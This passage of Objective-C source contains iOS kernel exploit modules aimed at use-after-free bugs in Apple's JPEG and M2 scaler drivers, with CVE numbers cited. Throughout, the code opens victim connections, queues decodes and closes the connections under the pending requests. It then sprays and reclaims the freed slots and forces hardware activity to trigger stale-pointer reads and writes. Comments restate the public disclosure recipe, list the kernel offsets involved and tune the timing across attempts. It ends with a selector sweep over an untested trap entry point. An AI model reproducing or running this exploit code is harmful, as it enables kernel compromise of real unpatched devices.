    jpegUAFFlog(hdr); [out appendFormat:@"%@\n", hdr];

    const int NT = 8, NI = 4;

    for (int round = 0; round < 3; round++) {
        NSString *rl = [NSString stringWithFormat:@"--- round %d ---", round];
        jpegUAFFlog(rl); [out appendFormat:@"%@\n", rl];

        // ONE connection: breaker first, then the burst, on the same handle
        io_connect_t v = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &v) != KERN_SUCCESS || !v) {
            jpegUAFFlog(@"open failed"); continue;
        }

        // breaker: garbage decodes on this same connection
        for (int k = 0; k < 4; k++) {
            JPEGIOStruct in, o; memset(&in, 0, sizeof in);
            in.sourceID = gID; in.destID = dID;
            in.width = W; in.height = H; in.outWidth = W; in.outHeight = H;
            in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
            in.outSize = W * H * 4;
            size_t os = sizeof o;
            kern_return_t kr = IOConnectCallStructMethod(v, 1, &in,
                sizeof in, &o, &os);
            jpegUAFFlog([NSString stringWithFormat:@"breaker %d: kr=%#x", k, kr]);
        }

        // burst: real JPEG, same connection, concurrent
        __block int okc = 0, errc = 0, otherc = 0;
        __block uint64_t maxms = 0;
        dispatch_group_t g = dispatch_group_create();
        for (int t = 0; t < NT; t++) {
            dispatch_group_async(g,
                dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
                for (int i = 0; i < NI; i++) {
                    JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                    in.sourceID = rID; in.destID = dID;
                    in.width = W; in.height = H;
                    in.outWidth = W; in.outHeight = H;
                    in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
                    in.outSize = W * H * 4;
                    size_t os = sizeof o;
                    uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
                    kern_return_t kr = IOConnectCallStructMethod(v, 1,
                        &in, sizeof in, &o, &os);
                    uint64_t dt = (clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0)
                                  / 1000000ULL;
                    if (kr == KERN_SUCCESS) __sync_fetch_and_add(&okc, 1);
                    else if (kr == 0xe00002c2 || kr == 0xe00002d1 ||
                             kr == 0xe00002bc) __sync_fetch_and_add(&errc, 1);
                    else __sync_fetch_and_add(&otherc, 1);
                    if (dt > maxms) __sync_fetch_and_add(&maxms, dt);
                }
            });
        }
        usleep(6000000);
        NSString *ql = [NSString stringWithFormat:
            @"queued so far: ok=%d errs=%d other=%d max=%llu ms",
            okc, errc, otherc, (unsigned long long)maxms];
        jpegUAFFlog(ql); [out appendFormat:@"%@\n", ql];

        IOServiceClose(v);
        jpegUAFFlog(@"closed under the queued requests");
        usleep(500000);

        int reclaimed = 0;
        for (int k = 0; k < 20; k++) {
            io_connect_t rc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &rc) != KERN_SUCCESS || !rc) continue;
            for (int j = 0; j < 5; j++) {
                if (jpegAsyncDecode(rc, rID, dID, W, H, 0x7D00 + j) == KERN_SUCCESS)
                    reclaimed++;
            }
            IOServiceClose(rc);
        }
        NSString *rl2 = [NSString stringWithFormat:@"reclaimed=%d", reclaimed];
        jpegUAFFlog(rl2); [out appendFormat:@"%@\n", rl2];

        for (int k = 0; k < 4; k++) {
            io_connect_t fc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &fc) != KERN_SUCCESS || !fc) continue;
            JPEGIOStruct in, o; memset(&in, 0, sizeof in);
            in.sourceID = rID; in.destID = dID;
            in.width = 64; in.height = 64; in.outWidth = 64; in.outHeight = 64;
            in.subsampling = 3; in.inSize = 913; in.outSize = 64 * 64 * 4;
            size_t os = sizeof o;
            kern_return_t kr = IOConnectCallStructMethod(fc, 1, &in, sizeof in, &o, &os);
            jpegUAFFlog([NSString stringWithFormat:@"force HW: kr=%#x", kr]);
            IOServiceClose(fc);
        }

        dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 25 * NSEC_PER_SEC));
        NSString *fl = [NSString stringWithFormat:
            @"final: ok=%d errs=%d other=%d max=%llu ms",
            okc, errc, otherc, (unsigned long long)maxms];
        jpegUAFFlog(fl); [out appendFormat:@"%@\n", fl];
        BOOL healthy = jpegHealth(svc);
        jpegUAFFlog([NSString stringWithFormat:@"driver %@",
                     healthy ? @"OK" : @"BROKEN"]);
        [out appendFormat:@"driver %@\n", healthy ? @"OK" : @"BROKEN"];
        if (!healthy) break;
    }

    IOObjectRelease(svc);
    CFRelease(rsrc); CFRelease(gsrc); CFRelease(dst);
    NSString *fin = [NSString stringWithFormat:@"uaf5 done, log: %@", jpegUAFFile()];
    jpegUAFFlog(fin); [out appendFormat:@"%@\n", fin];
    return out;
}

// ---- AppleM2ScalerCSCDriver scheduler UAF (CVE-2026-43655) ------------------
// This is the one remaining lead with an actual KERNEL WRITE in it, and it is
// affected on this device (fixed in iOS 26.5, this is 26.2 beta 1).
//
// Root cause: the driver keeps scheduler state shared across ALL scaler
// clients.  When a client's connection is closed, its per-client operation
// storage is freed but the shared scheduler heap is not purged of that
// client's pending entries.  A later scheduler pass then reads AND writes
// through pointers into memory that has since been reallocated to other
// connections.  Offsets touched through the stale pointer:
//     operation + 0xc94   credit/marker read
//     operation + 0xc1c   credit accounting WRITE
//     operation + 0x1fe4  scheduler state/flag WRITE
//
// Recipe from the public disclosure:
//   1. open a victim connection, create source/dest IOSurfaces
//   2. submit a synchronous baseline scaler operation (selector 1)
//   3. set a marker 0xDEAD0001 via selector 10 on the victim
//   4. submit 50 asynchronous scaler operations on the victim
//   5. IOServiceClose - frees the operation objects, stale entries remain
//   6. open 50 spray connections, set their marker to 0xBEEF0002, submit async
//      operations so the freed operation-pool slots get reused
//   7. a later scheduler cycle processes the stale victim entry, which now
//      points at memory owned by a spray connection
//
// SAFETY: this is expected to panic.  Everything is logged to
// Documents/jpeguaf.log as it happens.
NSString *ModScalerUAF(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    const uint32_t W = 512, H = 512;
    IOSurfaceRef src = jpegMakeDst(W, H);      // plain BGRA surface as source
    IOSurfaceRef dst = jpegMakeDst(W, H);
    if (!src || !dst) {
        [out appendString:@"surface creation failed\n"];
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        return out;
    }
    uint32_t sID = IOSurfaceGetID(src), dID = IOSurfaceGetID(dst);
    NSString *hdr = [NSString stringWithFormat:@"src=%u dst=%u %ux%u",
                     sID, dID, W, H];
    jpegUAFFlog(hdr); [out appendFormat:@"%@\n", hdr];

    // helper: one scaler operation on a connection.
    // IOSurfaceAcceleratorClient's operation struct is a blit descriptor; the
    // fields we know matter are the two surface IDs and the region.
    void (^op)(io_connect_t, uint32_t, uint32_t, uint64_t) =
        ^(io_connect_t c, uint32_t s, uint32_t d, uint64_t token) {
        uint8_t buf[0x100];
        memset(buf, 0, sizeof buf);
        *(uint32_t *)(buf + 0x00) = s;          // source surface ID
        *(uint32_t *)(buf + 0x04) = d;          // dest surface ID
        *(uint32_t *)(buf + 0x08) = W;          // width
        *(uint32_t *)(buf + 0x0C) = H;          // height
        *(uint64_t *)(buf + 0x10) = token;      // async token
        size_t outn = sizeof buf;
        IOConnectCallStructMethod(c, 1, buf, sizeof buf, buf, &outn);
    };
    // helper: set the marker (selector 10)
    void (^marker)(io_connect_t, uint64_t) = ^(io_connect_t c, uint64_t m) {
        uint64_t in[2] = {m, 0};
        IOConnectCallMethod(c, 10, in, 2, NULL, 0, NULL, NULL, NULL, NULL);
    };

    const int V_OPS = 50, SPRAY = 50, SPRAY_OPS = 4;

    for (int round = 0; round < 3; round++) {
        NSString *rl = [NSString stringWithFormat:@"--- round %d ---", round];
        jpegUAFFlog(rl); [out appendFormat:@"%@\n", rl];

        // victim
        io_connect_t v = 0;
        int r = openUserClient("AppleM2ScalerCSCDriver", 0, &v);
        if (r != 0) {
            NSString *e = [NSString stringWithFormat:
                           @"AppleM2ScalerCSCDriver: not openable (kr=%#x)", r];
            jpegUAFFlog(e); [out appendFormat:@"%@\n", e];
            break;
        }
        op(v, sID, dID, 0);                 // synchronous baseline
        marker(v, 0xDEAD0001);              // victim marker
        for (int i = 0; i < V_OPS; i++) op(v, sID, dID, 0x1000 + i);
        jpegUAFFlog(@"victim loaded, closing");
        IOServiceClose(v);                  // frees ops, stale entries remain

        // spray
        int sprayOK = 0;
        for (int i = 0; i < SPRAY; i++) {
            io_connect_t sc = 0;
            if (openUserClient("AppleM2ScalerCSCDriver", 0, &sc) != 0) continue;
            marker(sc, 0xBEEF0002);
            for (int j = 0; j < SPRAY_OPS; j++) op(sc, sID, dID, 0x2000 + j);
            sprayOK++;
            IOServiceClose(sc);
        }
        NSString *sl = [NSString stringWithFormat:@"spray connections=%d", sprayOK];
        jpegUAFFlog(sl); [out appendFormat:@"%@\n", sl];

        // drive scheduler cycles: keep submitting operations on live
        // connections, which is what makes the shared scheduler run
        for (int i = 0; i < 40; i++) {
            io_connect_t dc = 0;
            if (openUserClient("AppleM2ScalerCSCDriver", 0, &dc) != 0) continue;
            op(dc, sID, dID, 0x3000 + i);
            IOServiceClose(dc);
        }
        jpegUAFFlog(@"scheduler cycles driven");

        BOOL alive = YES;
        {
            io_connect_t hc = 0;
            if (openUserClient("AppleM2ScalerCSCDriver", 0, &hc) == 0) {
                IOServiceClose(hc);
            } else alive = NO;
        }
        NSString *hl = [NSString stringWithFormat:@"driver %@",
                        alive ? @"still openable" : @"GONE"];
        jpegUAFFlog(hl); [out appendFormat:@"%@\n", hl];
        if (!alive) break;
    }

    IOObjectRelease(0);
    CFRelease(src); CFRelease(dst);
    NSString *fin = [NSString stringWithFormat:@"scaler uaf done, log: %@",
                     jpegUAFFile()];
    jpegUAFFlog(fin); [out appendFormat:@"%@\n", fin];
    return out;
}

// ---- measure the scaler operation selectors --------------------------------
// The scheduler UAF ran without a panic, but its operation helper ignored the
// return code and the selector-1 struct layout was guessed, so whether any
// operation was actually queued is NOT known.  That is a gap in the measurement,
// not a result, and it is cheap to close: report the return code of selector 1
// and selector 10 with the layout that was used, then vary the fields.
NSString *ModScalerOpProbe(void) {
    NSMutableString *out = [NSMutableString string];
    io_connect_t c = 0;
    int r = openUserClient("AppleM2ScalerCSCDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleM2ScalerCSCDriver: not openable (kr=%#x)\n", r]; return out; }
    [out appendString:@"AppleM2ScalerCSCDriver type=0: OPEN - operation probe\n"];

    const uint32_t W = 512, H = 512;
    IOSurfaceRef src = jpegMakeDst(W, H);
    IOSurfaceRef dst = jpegMakeDst(W, H);
    if (!src || !dst) {
        [out appendString:@"surface creation failed\n"];
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOServiceClose(c);
        return out;
    }
    uint32_t sID = IOSurfaceGetID(src), dID = IOSurfaceGetID(dst);
    [out appendFormat:@"src=%u dst=%u\n", sID, dID];

    void (^op)(const char *, uint32_t, uint32_t, uint32_t, uint32_t, uint64_t) =
        ^(const char *label, uint32_t s, uint32_t d, uint32_t w, uint32_t h,
          uint64_t token) {
        uint8_t buf[0x100];
        memset(buf, 0, sizeof buf);
        *(uint32_t *)(buf + 0x00) = s;
        *(uint32_t *)(buf + 0x04) = d;
        *(uint32_t *)(buf + 0x08) = w;
        *(uint32_t *)(buf + 0x0C) = h;
        *(uint64_t *)(buf + 0x10) = token;
        size_t outn = sizeof buf;
        kern_return_t kr = IOConnectCallStructMethod(c, 1, buf, sizeof buf,
                                                     buf, &outn);
        [out appendFormat:@"  %-40s kr=%#x out=%zu B\n", label, kr, outn];
    };

    op("baseline (src,dst,512,512,0)", sID, dID, W, H, 0);
    op("token set",                    sID, dID, W, H, 0x1000);
    op("zeroed struct",                0, 0, 0, 0, 0);
    op("bad src id",                   0xdeadbeef, dID, W, H, 0);
    op("bad dst id",                   sID, 0xdeadbeef, W, H, 0);
    op("1x1",                          sID, dID, 1, 1, 0);
    op("65535x65535",                  sID, dID, 65535, 65535, 0);
    op("0x7fffffff sq",                sID, dID, 0x7fffffff, 0x7fffffff, 0);
    op("width 0",                      sID, dID, 0, H, 0);
    op("height 0",                     sID, dID, W, 0, 0);

    // selector 10 (the marker), as scalars
    const uint64_t marks[] = {0, 0xDEAD0001, 0xBEEF0002, 1, 0x4141414141414141ULL};
    for (int i = 0; i < 5; i++) {
        uint64_t in[2] = {marks[i], 0};
        uint64_t o[4] = {0}; uint32_t on = 4;
        kern_return_t kr = IOConnectCallMethod(c, 10, in, 2, NULL, 0,
                                               o, &on, NULL, NULL);
        [out appendFormat:@"  sel=10 marker=%#llx -> kr=%#x out=%#llx\n",
            (unsigned long long)marks[i], kr, (unsigned long long)o[0]];
    }

    // and the whole selector range with the struct, to see which accept at all
    int accepted = 0;
    for (uint32_t sel = 0; sel < 24; sel++) {
        uint8_t buf[0x100];
        memset(buf, 0, sizeof buf);
        *(uint32_t *)(buf + 0x00) = sID;
        *(uint32_t *)(buf + 0x04) = dID;
        *(uint32_t *)(buf + 0x08) = W;
        *(uint32_t *)(buf + 0x0C) = H;
        size_t outn = sizeof buf;
        kern_return_t kr = IOConnectCallStructMethod(c, sel, buf, sizeof buf,
                                                     buf, &outn);
        if (kr != 0xe00002c2 && kr != 0xe00002c0 && kr != 0xe00002bd) {
            accepted++;
            [out appendFormat:@"  sel=%2u struct 0x100 -> kr=%#x out=%zu B\n",
                sel, kr, outn];
        }
    }
    [out appendFormat:@"accepted (not bad-argument): %d of 24\n", accepted];

    CFRelease(src); CFRelease(dst);
    IOServiceClose(c);
    [out appendString:@"operation probe done\n"];
    return out;
}

// ---- prime the driver and HOLD the state for the Camera trigger ------------
// The public PoC's panic is deferred: the app primes the driver with async
// decodes and closes its connections, and then Camera performs its own SYNC
// decode, which waits 10 s, times out, and frees a request WITHOUT dequeuing
// its queue node.  A later HW completion walks the stale queue and reads
// *(node + 8).  On the A14 there is no MTE, so that read succeeds instead of
// faulting - which is what makes this device the target.
//
// An app cannot open Camera itself, so this module does the priming and then
// HOLDS the driver in that state, logging a marker so the operator knows when
// to open Camera.  Everything goes to Documents/jpeguaf.log, because a panic
// kills the streamed stdout but not the file.
NSString *ModJPEGCameraPrime(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceNameMatching("AppleJPEGDriver"));
    if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
                        IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { [out appendString:@"AppleJPEGDriver: service not found\n"]; return out; }

    const uint32_t W = 1024, H = 1024;
    jpegUAFFlog(@"step: generating JPEG");
    AveLog(@"    step: generating JPEG");
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    jpegUAFFlog([NSString stringWithFormat:@"step: JPEG %lu B",
                 (unsigned long)jpeg.length]);
    AveLog([NSString stringWithFormat:@"    step: JPEG %lu B",
            (unsigned long)jpeg.length]);
    if (!jpeg) { [out appendString:@"JPEG generation failed\n"]; IOObjectRelease(svc); return out; }
    jpegUAFFlog(@"step: creating surfaces");
    AveLog(@"    step: creating surfaces");
    IOSurfaceRef src = jpegMakeSrc(jpeg), dst = jpegMakeDst(W, H);
    if (!src || !dst) {
        [out appendString:@"surface creation failed\n"];
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        IOObjectRelease(svc);
        return out;
    }
    uint32_t sID = IOSurfaceGetID(src), dID = IOSurfaceGetID(dst);
    NSString *hdr = [NSString stringWithFormat:@"src=%u dst=%u jpeg=%lu B",
                     sID, dID, (unsigned long)jpeg.length];
    jpegUAFFlog(hdr); [out appendFormat:@"%@\n", hdr];
    jpegUAFFlog(@"step: priming");
    AveLog(@"    step: priming");

    // ---- phase 1: prime with async decodes, then close -------------------
    int victim = 0, reclaim = 0;
    for (int cyc = 0; cyc < 60; cyc++) {
        io_connect_t v = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &v) == KERN_SUCCESS && v) {
            for (int j = 0; j < 5; j++)
                if (jpegAsyncDecode(v, sID, dID, W, H, 0x4141 + j) == KERN_SUCCESS)
                    victim++;
            IOServiceClose(v);
        }
        for (int r = 0; r < 3; r++) {
            io_connect_t rc = 0;
            if (IOServiceOpen(svc, mach_task_self(), 0, &rc) == KERN_SUCCESS && rc) {
                for (int j = 0; j < 3; j++)
                    if (jpegAsyncDecode(rc, sID, dID, W, H, 0xBEEF + j) == KERN_SUCCESS)
                        reclaim++;
                IOServiceClose(rc);
            }
        }
    }
    NSString *p1 = [NSString stringWithFormat:
                    @"phase 1 primed: victim=%d reclaim=%d", victim, reclaim];
    jpegUAFFlog(p1); [out appendFormat:@"%@\n", p1];

    // ---- phase 2: HOLD the state, keep pressure, wait for Camera ---------
    jpegUAFFlog(@">>> HOLDING - OPEN CAMERA NOW <<<");
    [out appendString:@">>> HOLDING - OPEN CAMERA NOW <<<\n"];
    // HOLD WITHOUT SUBMITTING.  The public PoC's app primes and then goes quiet -
    // the system suspends it when the user switches to Camera.  The previous
    // attempt kept submitting async decodes during the hold, which keeps the
    // driver healthy instead of leaving it in the state the bug needs, and no
    // panic followed.  So: prime, then stay silent and let the stale queue sit.
    int held = 0;
    // 1800 iterations x 100 ms = 180 s of silence.  The previous window was
    // only 180 iterations (18 s) and its time label divided by 6 instead of 10,
    // so it under-reported the elapsed time by 1.67x - the operator opened
    // Camera after the window had already closed.
    for (int i = 0; i < 1800; i++) {          // ~3 minutes of SILENCE
        if ((i + 1) % 50 == 0) {              // every 5 s
            NSString *l = [NSString stringWithFormat:
                           @">>> HOLDING (silent) - OPEN CAMERA NOW <<<  t+%ds",
                           (i + 1) / 10];
            jpegUAFFlog(l); [out appendFormat:@"%@\n", l];
        }
        usleep(100000);
    }
    held = 0;
    jpegUAFFlog(@"hold window closed");
    [out appendString:@"hold window closed\n"];

    BOOL healthy = jpegHealth(svc);
    NSString *res = [NSString stringWithFormat:
        @"done: victim=%d reclaim=%d held=%d driver %@", victim, reclaim, held,
        healthy ? @"OK" : @"BROKEN"];
    jpegUAFFlog(res); [out appendFormat:@"%@\n", res];
    [out appendFormat:@"log: %@\n", jpegUAFFile()];

    IOObjectRelease(svc);
    CFRelease(src); CFRelease(dst);
    return out;
}

// ---- replay the stall hunt exactly, then close under the hung requests -----
// Camera is a dead end on this device: launching it always raises a Location
// Services modal ("Включите Службы геолокации...") that never goes away, so the
// viewfinder never starts and no sync decode happens.  (Verified by screenshot
// across two launches.)
//
// But Camera was never the point.  The stall hunt already proved WE can make
// sync decodes hang: 8 threads x 4 concurrent sync decodes on one connection
// gave max=120015 ms with ok=0 and 11 errors of 32.  A sync decode stuck in the
// driver's 10 s wait IS the timeout path - the only place pool_free() runs
// without dequeuing (req + 0x78).
//
// Rounds 2-5 failed to reproduce it because their connections had almost no
// history.  The stall hunt's connection had ~19 prior calls on it, including
// real decodes at 64/512/1024/2048, a garbage source, four truncated JPEGs and
// a too-small destination.  So this module replays that preamble EXACTLY, fires
// the concurrent burst on the same connection, waits for the requests to be
// stuck in the timeout, closes the connection under them, then reclaims.
NSString *ModJPEGUAF6(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    io_connect_t c = 0;
    int r = openUserClient("AppleJPEGDriver", 0, &c);
    if (r != 0) { [out appendFormat:@"AppleJPEGDriver: not openable (kr=%#x)\n", r]; return out; }
    jpegUAFFlog(@"connection open - replaying the stall-hunt preamble");
    [out appendString:@"connection open\n"];

    // ---- preamble: exactly the stall hunt's sequence ----------------------
    const uint32_t sizes[] = {64, 512, 1024, 2048};
    for (int i = 0; i < 4; i++) {
        uint32_t W = sizes[i], H = sizes[i];
        UIGraphicsBeginImageContext(CGSizeMake(W, H));
        [[UIColor redColor] setFill];
        UIRectFill(CGRectMake(0, 0, W, H));
        UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
        UIGraphicsEndImageContext();
        NSData *j = UIImageJPEGRepresentation(im, 0.9);
        if (!j) continue;
        IOSurfaceRef s = jpegMakeSrc(j), d = jpegMakeDst(W, H);
        if (!s || !d) { if (s) CFRelease(s); if (d) CFRelease(d); continue; }
        JPEGIOStruct in, o; memset(&in, 0, sizeof in);
        in.sourceID = IOSurfaceGetID(s); in.destID = IOSurfaceGetID(d);
        in.width = W; in.height = H; in.outWidth = W; in.outHeight = H;
        in.subsampling = 3; in.inSize = (uint32_t)j.length;
        in.outSize = W * H * 4;
        size_t os = sizeof o;
        IOConnectCallStructMethod(c, 1, &in, sizeof in, &o, &os);
        CFRelease(s); CFRelease(d);
    }
    jpegUAFFlog(@"preamble: real decodes done");

    // the 2048 JPEG, reused for the rest of the preamble
    const uint32_t W = 2048, H = 2048;
    UIGraphicsBeginImageContext(CGSizeMake(W, H));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, W, H));
    UIImage *im = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    NSData *jpeg = UIImageJPEGRepresentation(im, 0.9);
    if (!jpeg) { IOServiceClose(c); [out appendString:@"JPEG failed\n"]; return out; }

    size_t n = (jpeg.length + 0x3FFF) & ~0x3FFFUL;
    NSDictionary *gprops = @{
        (id)kIOSurfaceWidth: @(n), (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @1, (id)kIOSurfacePixelFormat: @0x20202020};
    IOSurfaceRef gsrc = IOSurfaceCreate((__bridge CFDictionaryRef)gprops);
    IOSurfaceRef dst = jpegMakeDst(W, H);
    if (gsrc) {
        IOSurfaceLock(gsrc, 0, NULL);
        memset(IOSurfaceGetBaseAddress(gsrc), 0x41, jpeg.length);
        IOSurfaceUnlock(gsrc, 0, NULL);
    }
    uint32_t gID = gsrc ? IOSurfaceGetID(gsrc) : 0;
    uint32_t dID = dst ? IOSurfaceGetID(dst) : 0;

    // garbage + truncated + too-small dest, all on the same connection
    if (gsrc && dst) {
        const double fracs[] = {0.5, 0.25, 0.1, 0.02};
        for (int pass = 0; pass < 2; pass++) {
            for (int i = 0; i < 4; i++) {
                size_t cut = (pass == 0) ? jpeg.length
                                         : (size_t)(jpeg.length * fracs[i]);
                if (cut < 16) continue;
                IOSurfaceRef s2 = IOSurfaceCreate((__bridge CFDictionaryRef)gprops);
                IOSurfaceRef d2 = jpegMakeDst(W, H);
                if (s2 && d2) {
                    IOSurfaceLock(s2, 0, NULL);
                    memcpy(IOSurfaceGetBaseAddress(s2), jpeg.bytes, cut);
                    IOSurfaceUnlock(s2, 0, NULL);
                    JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                    in.sourceID = IOSurfaceGetID(s2); in.destID = IOSurfaceGetID(d2);
                    in.width = W; in.height = H; in.outWidth = W; in.outHeight = H;
                    in.subsampling = 3;
                    in.inSize = (uint32_t)jpeg.length;   // declare MORE than present
                    in.outSize = W * H * 4;
                    size_t os = sizeof o;
                    IOConnectCallStructMethod(c, 1, &in, sizeof in, &o, &os);
                }
                if (s2) CFRelease(s2);
                if (d2) CFRelease(d2);
            }
        }
        jpegUAFFlog(@"preamble: garbage + truncated done");
    }

    // ---- the concurrent burst on the SAME connection ---------------------
    // NOTE: this must use the REAL JPEG source.  An earlier version used the
    // garbage source here, which the driver rejects instantly with 0xe00002d1,
    // so all 32 calls returned in under 10 ms and nothing ever queued - the
    // stall hunt's 120 s hang used the real 2048x2048 JPEG.
    IOSurfaceRef rsrc = jpegMakeSrc(jpeg);
    uint32_t rID = rsrc ? IOSurfaceGetID(rsrc) : 0;
    const int NT = 8, NI = 4;
    __block int okc = 0, errc = 0, otherc = 0;
    __block uint64_t maxms = 0;
    dispatch_group_t g = dispatch_group_create();
    for (int t = 0; t < NT; t++) {
        dispatch_group_async(g, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            for (int i = 0; i < NI; i++) {
                JPEGIOStruct in, o; memset(&in, 0, sizeof in);
                in.sourceID = rID; in.destID = dID;   // the REAL JPEG
                in.width = W; in.height = H;
                in.outWidth = W; in.outHeight = H;
                in.subsampling = 3; in.inSize = (uint32_t)jpeg.length;
                in.outSize = W * H * 4;
                size_t os = sizeof o;
                uint64_t t0 = clock_gettime_nsec_np(CLOCK_MONOTONIC);
                kern_return_t kr = IOConnectCallStructMethod(c, 1, &in,
                    sizeof in, &o, &os);
                uint64_t dt = (clock_gettime_nsec_np(CLOCK_MONOTONIC) - t0)
                              / 1000000ULL;
                if (kr == KERN_SUCCESS) __sync_fetch_and_add(&okc, 1);
                else if (kr == 0xe00002c2 || kr == 0xe00002d1 ||
                         kr == 0xe00002bc) __sync_fetch_and_add(&errc, 1);
                else __sync_fetch_and_add(&otherc, 1);
                if (dt > maxms) __sync_fetch_and_add(&maxms, dt);
            }
        });
    }
    usleep(15000000);          // 15 s: let them sit in the driver's timeout
    NSString *ql = [NSString stringWithFormat:
        @"burst after 15s: ok=%d errs=%d other=%d max=%llu ms",
        okc, errc, otherc, (unsigned long long)maxms];
    jpegUAFFlog(ql); [out appendFormat:@"%@\n", ql];

    // ---- close under the queued/hung requests ----------------------------
    IOServiceClose(c);
    jpegUAFFlog(@"closed under the queued requests");
    [out appendString:@"closed under the queued requests\n"];
    usleep(500000);

    // ---- reclaim the freed 0x440 slots -----------------------------------
    int reclaimed = 0;
    for (int k = 0; k < 20; k++) {
        io_connect_t rc = 0;
        if (openUserClient("AppleJPEGDriver", 0, &rc) != 0) continue;
        for (int j = 0; j < 5; j++) {
            if (jpegAsyncDecode(rc, gID, dID, W, H, 0x7E00 + j) == KERN_SUCCESS)
                reclaimed++;
        }
        IOServiceClose(rc);
    }
    NSString *rl = [NSString stringWithFormat:@"reclaimed=%d", reclaimed];
    jpegUAFFlog(rl); [out appendFormat:@"%@\n", rl];

    // ---- force HW activity so the stale queue is walked -------------------
    for (int k = 0; k < 6; k++) {
        io_connect_t fc = 0;
        if (openUserClient("AppleJPEGDriver", 0, &fc) != 0) continue;
        JPEGIOStruct in, o; memset(&in, 0, sizeof in);
        in.sourceID = gID; in.destID = dID;
        in.width = 64; in.height = 64; in.outWidth = 64; in.outHeight = 64;
        in.subsampling = 3; in.inSize = 913; in.outSize = 64 * 64 * 4;
        size_t os = sizeof o;
        kern_return_t kr = IOConnectCallStructMethod(fc, 1, &in, sizeof in, &o, &os);
        jpegUAFFlog([NSString stringWithFormat:@"force HW: kr=%#x", kr]);
        IOServiceClose(fc);
    }

    dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 30 * NSEC_PER_SEC));
    NSString *fl = [NSString stringWithFormat:
        @"final: ok=%d errs=%d other=%d max=%llu ms",
        okc, errc, otherc, (unsigned long long)maxms];
    jpegUAFFlog(fl); [out appendFormat:@"%@\n", fl];
    BOOL healthy = jpegHealth(0);   // opens its own connection
    jpegUAFFlog([NSString stringWithFormat:@"driver %@",
                 healthy ? @"OK" : @"BROKEN"]);
    [out appendFormat:@"driver %@\n", healthy ? @"OK" : @"BROKEN"];

    if (gsrc) CFRelease(gsrc);
    if (rsrc) CFRelease(rsrc);
    if (dst) CFRelease(dst);
    [out appendFormat:@"log: %@\n", jpegUAFFile()];
    return out;
}

// ---- probe IOConnectTrap2, an entry point never tested ---------------------
// Every probe so far used IOConnectCallMethod / IOConnectCallStructMethod.
// The public CVE-2026-64788 PoC uses IOConnectTrap2 instead - a different
// IOKit entry point with a different argument convention - and it is how it
// reaches the GPU resource path at all.  It has never been probed on any of
// the clients we can open, so this maps it.
//
// IOConnectTrap2 takes (connect, selector, arg0, arg1) as raw scalars with no
// struct marshalling, which means a driver that validates nothing there gets a
// direct 64-bit argument from us.
typedef kern_return_t (*IOConnectTrap2_fn)(io_connect_t, uint32_t,
                                           uint64_t, uint64_t);
typedef kern_return_t (*IOConnectTrap_fn)(io_connect_t, uint32_t);

NSString *ModTrapProbe(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn trap2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                       "IOConnectTrap2");
    IOConnectTrap_fn  trap1 = (IOConnectTrap_fn)dlsym(RTLD_DEFAULT,
                                                      "IOConnectTrap");
    if (!trap2) {
        [out appendString:@"IOConnectTrap2 not resolvable via dlsym\n"];
        return out;
    }
    [out appendString:@"IOConnectTrap2 resolved\n"];

    struct { const char *name; uint32_t type; } cl[] = {
        {"AppleJPEGDriver", 0},
        {"AppleKeyStore", 0},
        {"AppleM2ScalerCSCDriver", 0},
        {"AGXAcceleratorG15P_B0", 1},
        {"ANEDriverRoot", 1},
        {"IOCoreSurfaceRoot", 0},
        {"AppleCLCD2", 0},
    };
    for (int n = 0; n < 7; n++) {
        io_connect_t c = 0;
        int r = openUserClient(cl[n].name, cl[n].type, &c);
        if (r != 0) continue;
        [out appendFormat:@"%@ type=%u: OPEN\n",
            [NSString stringWithUTF8String:cl[n].name], cl[n].type];
        int live = 0, refused = 0, other = 0;
        for (uint32_t sel = 0; sel < 64; sel++) {
            kern_return_t kr = trap2(c, sel, 0, 0);
            if (kr == KERN_SUCCESS) {
                live++;
                [out appendFormat:@"  trap2 sel=%2u -> kr=0\n", sel];
            } else if (kr == 0xe00002c2 || kr == 0xe00002c0 ||
                       kr == 0xe00002bd) refused++;
            else {
                other++;
                [out appendFormat:@"  trap2 sel=%2u -> kr=%#x\n", sel, kr];
            }
        }
        [out appendFormat:@"  trap2 sweep: live=%d refused=%d other=%d\n",
            live, refused, other];
